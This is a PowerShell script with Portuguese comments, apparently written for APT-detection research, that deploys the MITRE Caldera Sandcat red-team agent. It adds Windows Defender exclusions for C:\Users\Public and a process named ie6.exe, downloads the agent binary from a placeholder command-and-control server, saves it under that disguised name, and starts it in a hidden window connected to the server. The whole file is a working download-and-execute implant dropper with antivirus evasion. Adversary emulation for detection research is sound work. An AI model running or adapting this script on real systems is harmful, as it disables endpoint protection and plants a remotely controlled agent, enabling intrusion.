# Script para deploy do agente Caldera Sandcat
# Autor: Ailton - Pesquisa APT Detection
# Data: 2025-11-10

$server = "https://IP_CALDEIRA:PORTA"
$agentPath = "C:\Users\Public\ie6.exe"

Write-Host "[*] Configurando exclusoes no Windows Defender..." -ForegroundColor Cyan

# Adicionar exclusoes ao Windows Defender
Add-MpPreference -ExclusionPath "C:\Users\Public" -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionProcess "ie6.exe" -ErrorAction SilentlyContinue

Start-Sleep -Seconds 2

Write-Host "[*] Baixando agente Sandcat do servidor Caldera..." -ForegroundColor Cyan

# Download do agente
try {
    $url = "$server/file/download"
    $wc = New-Object System.Net.WebClient
    $wc.Headers.add("platform", "windows")
    $wc.Headers.add("file", "sandcat.go")
    $data = $wc.DownloadData($url)
    Write-Host "[+] Download concluido com sucesso!" -ForegroundColor Green
}
catch {
    Write-Host "[-] Erro no download: $_" -ForegroundColor Red
    exit 1
}

Write-Host "[*] Finalizando processos anteriores do agente..." -ForegroundColor Cyan

# Parar processos anteriores
Get-Process | Where-Object {$_.Path -eq $agentPath} | Stop-Process -Force -ErrorAction SilentlyContinue

# Remover arquivo antigo
Remove-Item $agentPath -Force -ErrorAction SilentlyContinue

Write-Host "[*] Gravando novo agente em disco..." -ForegroundColor Cyan

# Gravar arquivo
try {
    [System.IO.File]::WriteAllBytes($agentPath, $data)
    Write-Host "[+] Agente gravado em: $agentPath" -ForegroundColor Green
}
catch {
    Write-Host "[-] Erro ao gravar arquivo: $_" -ForegroundColor Red
    exit 1
}

Write-Host "[*] Iniciando agente Sandcat..." -ForegroundColor Cyan

# Executar agente
try {
    Start-Process -FilePath $agentPath -ArgumentList "-server $server -group red" -WindowStyle Hidden
    Write-Host "[+] Agente iniciado com sucesso!" -ForegroundColor Green
    Write-Host "[*] Servidor: $server" -ForegroundColor Yellow
    Write-Host "[*] Grupo: red" -ForegroundColor Yellow
}
catch {
    Write-Host "[-] Erro ao iniciar agente: $_" -ForegroundColor Red
    exit 1
}

Write-Host ""
Write-Host "[OK] Deploy concluido! Verifique o dashboard do Caldera." -ForegroundColor Green